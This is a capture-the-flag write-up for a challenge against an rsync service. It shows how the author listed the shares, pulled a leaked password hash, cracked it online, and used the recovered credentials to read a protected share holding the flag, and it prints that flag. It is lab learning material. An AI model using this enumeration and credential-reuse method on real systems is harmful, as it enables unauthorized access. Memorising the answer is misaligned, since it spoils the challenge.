# sharing

pwn the service to get the flag

`challenges.ctf.sikt.no:5009`

# Writeup

Started by telnetting into the server, discovering it is `rsyncd` and requires the correct protocol.

```bash
$ telnet challenges.ctf.sikt.no 5009
Trying 13.48.166.53...
Connected to challenges.ctf.sikt.no.
Escape character is '^]'.
@RSYNCD: 31.0 sha512 sha256 sha1 md5 md4
test
@ERROR: protocol startup error
Connection closed by foreign host.
```

While googling we find that rsync client will talk to this server, and indeed it does. we get two shares, one open and one protected.

```bash
$ rsync -av --list-only rsync://challenges.ctf.sikt.no:5009/

open            Open share
protected       Protected share
```

I list the files in the open one and downloads the two files

```bash
$ rsync -av --list-only rsync://challenges.ctf.sikt.no:5009/open
receiving file list ... done
drwxr-xr-x        4096 2024/10/04 14:44:06 .
-rw-rw-r--         128 2024/09/03 12:23:47 password_hash.txt
-rw-rw-r--           3 2024/10/04 14:42:37 users

sent 16 bytes  received 130 bytes  292.00 bytes/sec
total size is 131  speedup is 0.90
```

[users](./users) and [password_hash.txt](./password_hash.txt) contains a username and password hash, that hash is found on CrackStation.

![alt text](image.png)

All we have to do now is to check if this user has access to the protected area. we try with user `ted` and enter password `grape` and bingo!

```bash
$ rsync -av --list-only rsync://ted@challenges.ctf.sikt.no:5009/protected
Password: 
receiving file list ... done
dr-xr-xr-x        4096 2024/10/04 14:44:05 .
-r-xr-xr-x          26 2024/09/03 12:23:47 flag.txt

sent 16 bytes  received 98 bytes  45.60 bytes/sec
total size is 26  speedup is 0.23
````

Downloading the flag using rsync and we got [flag.txt](./flag.txt) containing `SiktCTF{Sh4r1nG_1s_C4r1nG}`
